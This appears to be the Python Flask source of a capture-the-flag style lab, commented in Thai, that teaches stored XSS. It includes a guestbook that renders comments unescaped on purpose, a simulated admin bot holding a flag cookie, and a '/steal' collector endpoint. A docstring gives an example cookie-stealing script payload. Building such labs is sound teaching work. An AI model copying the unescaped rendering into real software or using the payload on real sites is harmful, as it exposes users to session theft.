"""
Challenge: Stored XSS (ความยาก: Medium)
ช่องโหว่: Stored XSS ในเว็บบอร์ด (guestbook)
          comment ที่ผู้ใช้โพสต์ ถูกเก็บไว้แล้ว render กลับมา "โดยไม่ sanitize"
          -> ฝัง <script> ได้ และจะทำงานในเบราว์เซอร์ของทุกคนที่เปิดหน้านี้

จุดประสงค์ทางการศึกษา:
  ผู้เรียนต้องโพสต์ comment ที่มี payload ขโมย cookie ของ "แอดมิน"
  มี admin bot จำลองที่เข้ามาดูบอร์ดเป็นระยะ (ทุก ~8 วิ) โดยแอดมินถือ
  cookie ลับที่มี flag อยู่ เมื่อ payload ของผู้เรียนทำงานในบริบทของแอดมิน
  cookie (= flag) จะถูกส่งไปที่ "ตัวเก็บข้อมูลของผู้โจมตี" (/stolen) ให้ผู้เรียนไปอ่าน

หมายเหตุด้านความปลอดภัยของตัวแล็บเอง (ไม่ใช่ช่องโหว่ที่ต้องการให้เจาะ):
  - รันด้วย non-root user (กำหนดใน Dockerfile)
  - เก็บ comment ในหน่วยความจำเท่านั้น (reset ทุกครั้งที่ container start)
  - FLAG มาจาก environment variable (สุ่มต่อ instance ได้ รองรับ multi-tenant)
  - admin bot เป็น "การจำลอง" ภายใน process เดียวกัน ไม่เปิดเน็ตออกนอก container
"""

import os
import time
import threading
from datetime import datetime

from flask import Flask, request, render_template_string, redirect

app = Flask(__name__)

# FLAG override ได้ผ่าน env var เพื่อให้แต่ละ instance มี flag ไม่ซ้ำ
FLAG = os.environ.get("CHALLENGE_FLAG", "FLAG{st0r3d_xss_c00k13_th3ft_d3m0}")

# cookie ลับของแอดมิน — ข้างในมี flag (นี่คือสิ่งที่ผู้เรียนต้องขโมย)
ADMIN_COOKIE = f"session={FLAG}"

# ----- สถานะในหน่วยความจำ (reset ทุกครั้งที่ start) -----
COMMENTS = []          # รายการ comment: [{"name":..., "message":...}]
STOLEN = []            # ข้อมูลที่ "รั่ว" จากแอดมิน: [{"cookie":..., "when":...}]
_triggered = set()     # index ของ comment ที่ทำให้ bot โดนแล้ว (กันบันทึกซ้ำ)
_lock = threading.Lock()


# ==========================================================================
# Admin bot — จำลอง "แอดมินเปิดดูบอร์ด" เป็นระยะ
#
# แทนที่จะรัน headless browser จริง (หนักเกินไปสำหรับ lab) เราจำลองพฤติกรรม
# สำคัญ: ถ้ามี comment ที่ (1) ฝัง <script> และ (2) พยายามอ่าน document.cookie
# = payload ขโมย cookie สำเร็จ -> cookie ของแอดมิน (ซึ่งมี flag) จะถูกส่งออกไป
# ที่ตัวเก็บข้อมูล (STOLEN) ให้ผู้เรียนไปอ่าน
# ==========================================================================
def admin_bot():
    while True:
        time.sleep(8)
        with _lock:
            for i, c in enumerate(COMMENTS):
                if i in _triggered:
                    continue
                msg = c["message"].lower()
                # payload ต้องมีทั้ง <script> และการอ่าน document.cookie
                if "<script" in msg and "document.cookie" in msg:
                    STOLEN.append({
                        "cookie": ADMIN_COOKIE,
                        "when": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    })
                    _triggered.add(i)


# ==========================================================================
# หน้าเว็บบอร์ด (guestbook)
# ==========================================================================
PAGE = """
<!doctype html>
<html lang="th">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>MKT Guestbook</title>
  <style>
    body { font-family: system-ui, sans-serif; background:#1C1A16; color:#F2F4F1;
           max-width:720px; margin:0 auto; padding:24px; }
    h1 { color:#FFB020; }
    .note { background:#31302E; border-left:4px solid #0B7A72; padding:10px 14px;
            border-radius:8px; font-size:14px; margin-bottom:18px; }
    form { background:#31302E; padding:16px; border-radius:12px; margin-bottom:22px; }
    input, textarea { width:100%; box-sizing:border-box; background:#BEBEBE; color:#1C1A16;
                      border:none; border-radius:6px; padding:9px; margin:6px 0; font-weight:bold; }
    button { background:#0B7A72; color:#F2F4F1; border:none; border-radius:6px;
             padding:10px 20px; font-weight:bold; cursor:pointer; }
    .comment { background:#31302E; padding:12px 14px; border-radius:10px; margin:10px 0; }
    .comment .who { color:#FFB020; font-weight:bold; font-size:13px; }
    .collector { background:#2a1414; border:1px solid #842E2E; border-radius:10px;
                 padding:12px 14px; margin-top:26px; }
    .collector h3 { color:#ff8a8a; margin:0 0 8px; }
    code { background:#1C1A16; padding:2px 6px; border-radius:4px; }
  </style>
</head>
<body>
  <h1>📓 MKT Guestbook</h1>
  <div class="note">
    📢 ฝากข้อความถึงทีมงานได้เลย — <b>แอดมินจะเข้ามาอ่านข้อความใหม่ทุกๆ ไม่กี่วินาที</b>
    (แอดมินล็อกอินอยู่ และถือ session cookie ลับ 👀)
  </div>

  <form method="POST" action="/post">
    <input name="name" placeholder="ชื่อของคุณ" required>
    <textarea name="message" rows="3" placeholder="ข้อความ..." required></textarea>
    <button type="submit">โพสต์</button>
  </form>

  <h3>ข้อความทั้งหมด ({{ comments|length }})</h3>
  {% for c in comments %}
    <div class="comment">
      <div class="who">{{ c.name }}</div>
      {# *** ช่องโหว่ตั้งใจ: render message โดยไม่ escape (| safe) *** #}
      <div class="body">{{ c.message | safe }}</div>
    </div>
  {% else %}
    <p style="opacity:.6">ยังไม่มีข้อความ มาเป็นคนแรกสิ!</p>
  {% endfor %}

  <div class="collector">
    <h3>🕵️ Attacker's Collector (/stolen)</h3>
    <p style="font-size:13px;opacity:.85">
      ข้อมูลที่ payload ของคุณขโมยมาได้จะโผล่ที่นี่ —
      ลองฝัง script อ่าน <code>document.cookie</code> ดูสิ
    </p>
    {% for s in stolen %}
      <div>🍪 <code>{{ s.cookie }}</code> <small>({{ s.when }})</small></div>
    {% else %}
      <p style="opacity:.6">ยังไม่มีข้อมูลที่ขโมยได้...</p>
    {% endfor %}
  </div>
</body>
</html>
"""


@app.route("/", methods=["GET"])
def index():
    return render_template_string(PAGE, comments=COMMENTS, stolen=STOLEN)


@app.route("/post", methods=["POST"])
def post():
    name = request.form.get("name", "").strip() or "ไม่ระบุชื่อ"
    message = request.form.get("message", "").strip()
    if message:
        with _lock:
            COMMENTS.append({"name": name, "message": message})
    return redirect("/")


@app.route("/steal", methods=["GET"])
def steal():
    """
    ตัวเก็บข้อมูลของ "ผู้โจมตี" — เผื่อผู้เรียนอยาก exfiltrate มาที่นี่เอง
    เช่น payload: <script>new Image().src='/steal?c='+document.cookie</script>
    """
    data = request.args.get("c", "")
    if data:
        with _lock:
            STOLEN.append({
                "cookie": data,
                "when": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            })
    return {"status": "collected"}, 200


@app.route("/healthz")
def healthz():
    """ใช้สำหรับ Lab Manager เช็คว่า container พร้อมหรือยัง"""
    return {"status": "ok"}, 200


# เริ่ม admin bot ตั้งแต่โหลด module (ให้ทำงานไม่ว่ารันผ่าน flask run หรือ python app.py)
threading.Thread(target=admin_bot, daemon=True).start()


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5001)
